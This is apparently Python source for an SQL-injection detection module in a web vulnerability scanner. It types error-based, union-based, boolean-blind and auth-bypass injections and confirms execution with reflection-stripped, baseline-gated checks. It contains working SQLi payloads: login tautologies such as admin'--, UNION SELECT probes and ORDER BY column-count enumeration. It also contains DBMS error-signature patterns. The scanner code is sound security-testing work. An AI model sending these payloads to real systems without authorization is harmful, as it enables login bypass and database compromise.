"""Technique-aware SQL injection detection.

The sibling of :mod:`core.detection.xss_context`, for SQLi. Instead of flagging
on a reflected payload, a single slow response, or a "response looks different"
heuristic (the legacy SQLiVerifier's FP sources), it TYPES the injectable
technique and confirms EXECUTION:

    error-based   -- a genuine DBMS error appears that is NOT a substring of the
                     payload (reflection) and NOT already in the baseline.
    union-based   -- an arithmetic marker the DBMS must COMPUTE (e.g. 73*101 ->
                     7373) appears in the response. The payload carries the
                     expression, never the product, so the product's presence
                     proves the injected SELECT ran.
    boolean-blind -- a TRUE condition reproduces the baseline while a FALSE
                     condition diverges, stable across a repeat.

    time-blind is intentionally NOT re-implemented here: the crawler's existing
    timing detector (with the learning_db timing_thresholds) owns it.

Every confirmation is reflection-stripped and baseline-gated, so echoing the
payload or a static error page cannot confirm. The pure helpers are offline
testable; the driver orchestrates them over an ``inject(value)`` boundary,
exactly like probe_and_confirm_xss.
"""

from __future__ import annotations

import difflib
import re
from dataclasses import dataclass, field
from enum import Enum
from typing import Callable, List, Optional, Tuple

try:  # reuse the canonical reflection stripper; fall back if unavailable
    from vulnerability_verifier import _strip_reflection
except ImportError:  # pragma: no cover - exercised via crawler import paths
    try:
        from core.vulnerability_verifier import _strip_reflection
    except ImportError:
        def _strip_reflection(response_text: str, payload: str) -> str:
            if not response_text or not payload:
                return response_text or ""
            import html as _html
            import urllib.parse as _url
            out = response_text
            for variant in {payload, _html.escape(payload), _url.quote(payload)}:
                if variant:
                    out = re.sub(re.escape(variant), ' ', out, flags=re.IGNORECASE)
            return out


class SQLiTechnique(str, Enum):
    ERROR_BASED = "error-based"
    UNION_BASED = "union-based"
    BOOLEAN_BLIND = "boolean-blind"
    AUTH_BYPASS = "auth-bypass"


# Markers that indicate an authenticated/success response. Kept DELIBERATELY
# narrow and auth-specific: an auth-bypass is confirmed only when a tautology
# makes one of these appear in a response the benign (failing) baseline lacked.
# Bare English words (welcome/logout/"my account") were removed — a boolean-SQLi
# search that returns rows containing e.g. a product named "Welcome Mat" would
# otherwise be mis-reported as a CRITICAL auth bypass (verified false positive).
# A JWT, an "authentication" object, a roles array or a session cookie cannot be
# faked by reflected content, so these stay sound; classic logins that set a
# session cookie are still caught via Set-Cookie.
_AUTH_SUCCESS_MARKERS = [
    r'"authentication"', r'"token"\s*:', r'\beyJ[A-Za-z0-9_-]{10,}\.',  # JSON/JWT
    r'"success"\s*:\s*true', r'"roles?"\s*:\s*\[',
    r'Set-Cookie:[^\n]*(session|auth|jwt|token)',
]


# DBMS error signatures (curated; aligned with SQLiVerifier.sql_errors). None of
# these are substrings of the probes below, so matching them on the stripped,
# baseline-diffed body is sound.
_DBMS_ERRORS = {
    'mysql': [
        r"SQL syntax.*MySQL", r"Warning.*\bmysqli?_",
        r"MySqlException", r"check the manual that corresponds to your (MySQL|MariaDB)",
        r"com\.mysql\.jdbc", r"You have an error in your SQL syntax",
    ],
    'postgresql': [
        r"PostgreSQL.*ERROR", r"Warning.*\bpg_", r"PG::SyntaxError:",
        r"org\.postgresql\.util\.PSQLException", r"unterminated quoted string at or near",
    ],
    'mssql': [
        r"Driver.* SQL[\-\_ ]*Server", r"OLE DB.* SQL Server",
        r"\bSQL Server.*Driver", r"System\.Data\.SqlClient\.",
        r"Unclosed quotation mark after the character string",
    ],
    'oracle': [
        r"\bORA-\d{4,5}", r"Oracle error", r"quoted string not properly terminated",
    ],
    'sqlite': [
        r"SQLite3?::", r"\[SQLITE_ERROR\]", r"System\.Data\.SQLite\.SQLiteException",
        r"unrecognized token:",
        # Node/Sequelize + raw node-sqlite3 surface the error as "SQLITE_ERROR:
        # ..." WITHOUT brackets (OWASP Juice Shop's /rest/products/search). The
        # bracketed/`::` forms above miss it, so match the bare token too.
        r"\bSQLITE_ERROR\b", r"SequelizeDatabaseError",
    ],
}

_MAX_UNION_COLUMNS = 12


@dataclass(frozen=True)
class SQLiFinding:
    technique: SQLiTechnique
    payload: str
    confidence: int
    evidence: str
    dbms: str = ""


# --------------------------------------------------------------------------- #
# Error-based
# --------------------------------------------------------------------------- #

def confirm_error_based(payload: str, response_text: str,
                        baseline_text: Optional[str] = None) -> Tuple[Optional[str], str]:
    """Return (dbms, evidence) if a genuine DBMS error is present, else (None, "").

    The error must survive reflection-stripping (so a payload that literally
    contains "SQL syntax" cannot self-confirm) and must be NEW vs the baseline
    (so a page that always renders an error is not mistaken for injection).
    """
    if not response_text:
        return None, ""
    stripped = _strip_reflection(response_text, payload)
    for dbms, patterns in _DBMS_ERRORS.items():
        for pattern in patterns:
            if re.search(pattern, stripped, re.I):
                if baseline_text and re.search(pattern, baseline_text, re.I):
                    continue  # pre-existing on the page -> not our injection
                return dbms, f"DBMS error ({dbms}) not in payload/baseline: {pattern}"
    return None, ""


# --------------------------------------------------------------------------- #
# Union-based (arithmetic marker)
# --------------------------------------------------------------------------- #

# Two 3-digit primes; their product (506951) is a stable, uncommon 6-digit
# number unlikely to occur on a normal page.
_UNION_A, _UNION_B = 613, 827


def union_marker() -> Tuple[str, str]:
    """Return (expression, product_str). The DBMS computes the product; the
    payload only ever carries the expression, so the product appearing in the
    response proves execution (same trick as SSTI/XSS computed markers)."""
    return f"{_UNION_A}*{_UNION_B}", str(_UNION_A * _UNION_B)


def _union_payloads(original_value: str, columns: int) -> List[str]:
    """UNION SELECT payloads placing the arithmetic marker in each column, for
    both numeric and string injection contexts."""
    expr, _ = union_marker()
    payloads = []
    for marker_col in range(columns):
        cols = ",".join(expr if i == marker_col else "NULL" for i in range(columns))
        payloads.append(f"-1 UNION SELECT {cols}-- -")                 # numeric context
        payloads.append(f"{original_value}' UNION SELECT {cols}-- -")  # string context
    return payloads


def confirm_union(response_text: str, payload: str,
                  baseline_text: Optional[str] = None) -> bool:
    """The computed product appears in the (stripped, baseline-new) response."""
    if not response_text:
        return False
    _, product = union_marker()
    stripped = _strip_reflection(response_text, payload)
    if product not in stripped:
        return False
    if baseline_text and product in baseline_text:
        return False
    return True


# --------------------------------------------------------------------------- #
# Boolean-blind
# --------------------------------------------------------------------------- #

def boolean_payloads(original_value: str) -> List[Tuple[str, str]]:
    """(true_payload, false_payload) pairs for numeric and string contexts.

    Each context has TWO variants: raw and ``-- -`` terminated. The terminator
    matters when the sink appends extra SQL after the injection point (e.g.
    ``WHERE id=<v> AND status='active'``) — without it, the trailing clause
    turns the full query into a syntax error, losing the boolean differential.
    """
    ov = original_value
    return [
        (f"{ov} AND 1=1", f"{ov} AND 1=2"),
        (f"{ov} AND 1=1-- -", f"{ov} AND 1=2-- -"),
        (f"{ov}' AND '1'='1", f"{ov}' AND '1'='2"),
        (f"{ov}' AND 1=1-- -", f"{ov}' AND 1=2-- -"),
        (f"{ov}') AND ('1'='1", f"{ov}') AND ('1'='2"),
        (f"{ov}') AND 1=1-- -", f"{ov}') AND 1=2-- -"),
    ]


def _norm_len(text: Optional[str]) -> int:
    return len(text or "")


# Content-divergence signal for the boolean oracle (see confirm_boolean).
# Bounded so the O(n*m) matcher stays cheap regardless of body size; the cap
# only lowers the measured similarity (under-counts matches), so it can make
# two pages look MORE different, never hide a real divergence.
_BOOL_CONTENT_CAP = 4000
# TRUE-vs-FALSE content ratio at/below which the two responses are considered
# to diverge in CONTENT. Deliberately conservative (a strong, not marginal,
# difference) so volatile page noise does not manufacture a boolean oracle;
# the driver's TRUE/FALSE repeat filters transient differences on top of this.
_BOOL_CONTENT_DIVERGE = 0.60


def _content_ratio(a: Optional[str], b: Optional[str]) -> float:
    """Bounded difflib similarity (0..1) between two response bodies."""
    a = (a or "")[:_BOOL_CONTENT_CAP]
    b = (b or "")[:_BOOL_CONTENT_CAP]
    if not a and not b:
        return 1.0
    return difflib.SequenceMatcher(None, a, b).ratio()


def confirm_boolean(baseline_text: Optional[str], true_text: Optional[str],
                    false_text: Optional[str]) -> bool:
    """TRUE condition reproduces the baseline, FALSE condition diverges.

    TRUE must stay within 5% of the baseline length (it reproduced the benign
    page). FALSE must diverge from TRUE by LENGTH (>15%) **or by CONTENT** (a
    bounded similarity at/below ``_BOOL_CONTENT_DIVERGE``). The content signal
    closes a real gap: a sink whose TRUE/FALSE pages are the SAME SIZE but
    DIFFERENT text — same template rendering a row vs. a "no results" block of
    equal length, a different record set — was invisible to the length-only
    check and so was missed. Requiring ``true_matches_base`` AND a strong
    divergence still rules out "any difference = SQLi" (the legacy
    similarity<0.7 FP).
    """
    if not baseline_text or not true_text or not false_text:
        return False
    base, t, f = _norm_len(baseline_text), _norm_len(true_text), _norm_len(false_text)
    if base == 0 or t == 0:
        return False
    true_matches_base = abs(t - base) <= 0.05 * base
    false_diverges = (
        abs(f - t) > 0.15 * max(t, 1)
        or _content_ratio(true_text, false_text) <= _BOOL_CONTENT_DIVERGE
    )
    return true_matches_base and false_diverges


# --------------------------------------------------------------------------- #
# Auth-bypass (login / API tautology: fail -> success)
# --------------------------------------------------------------------------- #

def auth_bypass_payloads(original_value: str) -> List[str]:
    """Classic login/auth tautologies to flip a failing credential to success."""
    ov = original_value
    return [
        f"{ov}' OR '1'='1", f"{ov}' OR 1=1-- ", f"{ov}' OR 1=1#",
        f"{ov}'--", f"{ov}' OR '1'='1'-- ", "' OR '1'='1", "' OR 1=1-- ",
        "admin'-- ", "admin'#",
    ]


def confirm_auth_bypass(baseline_text: Optional[str], injected_text: Optional[str]) -> Tuple[bool, str]:
    """Confirmed when a tautology makes an auth/success marker appear that the
    benign (failing) baseline did NOT contain.

    FP-resistant: the baseline must LACK every success marker (i.e. it really is
    a failed auth), and the injected response must introduce one. A reflected
    payload cannot fake a JWT / "authentication" object, so this proves the
    query logic was subverted, not merely echoed.
    """
    if not injected_text:
        return False, ""
    base = baseline_text or ""
    for pattern in _AUTH_SUCCESS_MARKERS:
        if re.search(pattern, injected_text, re.I) and not re.search(pattern, base, re.I):
            return True, f"auth/success marker appeared only after injection: {pattern}"
    return False, ""


# --------------------------------------------------------------------------- #
# Driver: probe -> type technique -> confirm execution
# --------------------------------------------------------------------------- #

def probe_and_confirm_sqli(
    inject: Callable[[str], Optional[str]],
    *,
    original_value: str = "1",
    baseline_text: Optional[str] = None,
) -> Optional[SQLiFinding]:
    """Run the technique-typing SQLi process against an ``inject`` boundary.

    ``inject(value)`` sends ``value`` as the parameter and returns the response
    body (or None). Tries error-based, then union-based, then boolean-blind;
    returns the FIRST confirmed :class:`SQLiFinding`, else None. Confirmation
    always requires executed-not-reflected evidence, so this does not produce
    the legacy heuristic's false positives.
    """
    if baseline_text is None:
        baseline_text = inject(original_value)

    # 1) error-based -----------------------------------------------------------
    # Probe set covers the common DBMS syntax breakers from sql-injection.md:
    # single/double quote, close-paren, backslash (MySQL escape of following
    # quote), comma (invalid position inside LIMIT/IN), double-apostrophe
    # (SQL-standard escape that still errors inside concat) and backtick
    # (MySQL identifier quote). JSON_EXTRACT is a function-call error probe
    # for APIs that filter raw quotes but accept JSON syntax (MySQL 5.7+).
    error_probes = (
        f"{original_value}'",
        f"{original_value}\"",
        f"{original_value}')",
        f"{original_value}\\",
        f"{original_value},",
        f"{original_value}''",
        f"{original_value}`",
        f"{original_value} AND JSON_EXTRACT('{{\"a\":1}}','$.a')=1",
    )
    for payload in error_probes:
        resp = inject(payload)
        if not resp:
            continue
        dbms, evidence = confirm_error_based(payload, resp, baseline_text)
        if dbms:
            return SQLiFinding(SQLiTechnique.ERROR_BASED, payload, 90, evidence, dbms)

    # 2) auth-bypass (login/API tautology flips fail -> success) ---------------
    # Only meaningful when the baseline is a FAILED auth (no success marker);
    # otherwise the markers would already be present and nothing confirms.
    if baseline_text and not any(re.search(p, baseline_text, re.I) for p in _AUTH_SUCCESS_MARKERS):
        for payload in auth_bypass_payloads(original_value):
            resp = inject(payload)
            ok, evidence = confirm_auth_bypass(baseline_text, resp)
            if ok:
                return SQLiFinding(SQLiTechnique.AUTH_BYPASS, payload, 90, evidence, "")

    # 3) union-based (needs column count; cheap ORDER BY probe) ----------------
    columns = _detect_column_count(inject, original_value, baseline_text)
    if columns:
        for payload in _union_payloads(original_value, columns):
            resp = inject(payload)
            if resp and confirm_union(resp, payload, baseline_text):
                _, product = union_marker()
                return SQLiFinding(SQLiTechnique.UNION_BASED, payload, 90,
                                   f"UNION arithmetic marker {product} reflected (query executed)",
                                   "")

    # 3) boolean-blind ---------------------------------------------------------
    for true_p, false_p in boolean_payloads(original_value):
        t = inject(true_p)
        f = inject(false_p)
        if confirm_boolean(baseline_text, t, f):
            # one repeat to rule out transient differences
            t2 = inject(true_p)
            f2 = inject(false_p)
            if confirm_boolean(baseline_text, t2, f2):
                return SQLiFinding(SQLiTechnique.BOOLEAN_BLIND, true_p, 80,
                                   "Boolean differential stable (TRUE==baseline, FALSE diverges)",
                                   "")
    return None


def _detect_column_count(inject, original_value, baseline_text) -> Optional[int]:
    """Find the ORDER BY column count by watching where the response DIVERGES.

    ``ORDER BY n`` stays valid (response resembles the baseline) while n <= the
    real column count, then diverges (a DBMS error, or a markedly different
    body) at n = count + 1. The ORDER BY overflow error ("Unknown column N in
    'order clause'") is NOT a syntax-error signature, so we detect the boundary
    by divergence, not by :func:`confirm_error_based` alone. Returns the last
    valid n, or None when inconclusive (blind / no observable boundary), in
    which case union is skipped.
    """
    base_len = _norm_len(baseline_text)

    def _diverged(resp, payload):
        if resp is None:
            return None  # request failed
        dbms, _ = confirm_error_based(payload, resp, baseline_text)
        length_diverged = base_len > 0 and abs(_norm_len(resp) - base_len) > 0.20 * base_len
        return bool(dbms or length_diverged)

    # NB: niente str.format — original_value può contenere graffe letterali
    # (es. valore '{api_key}' da ?key={api_key}), che format interpreterebbe
    # come campi → KeyError e SQLi silenziosamente fallita (bug live). Si
    # concatena con f-string su `n`.
    for prefix in (f"{original_value} ORDER BY ",
                   f"{original_value}' ORDER BY "):
        # Fast-fail: if ORDER BY way past any real column count does NOT diverge,
        # the sink ignores the injection here — skip the full scan (1 probe, not
        # ~13) so non-injectable params stay cheap.
        probe_high = f"{prefix}{_MAX_UNION_COLUMNS + 40}-- -"
        if not _diverged(inject(probe_high), probe_high):
            continue
        last_ok = 0
        for n in range(1, _MAX_UNION_COLUMNS + 2):
            p = f"{prefix}{n}-- -"
            div = _diverged(inject(p), p)
            if div is None:
                break
            if div:
                if last_ok >= 1:
                    return last_ok
                break  # diverged immediately (e.g. quote broke it) -> try next template
            last_ok = n
    return None
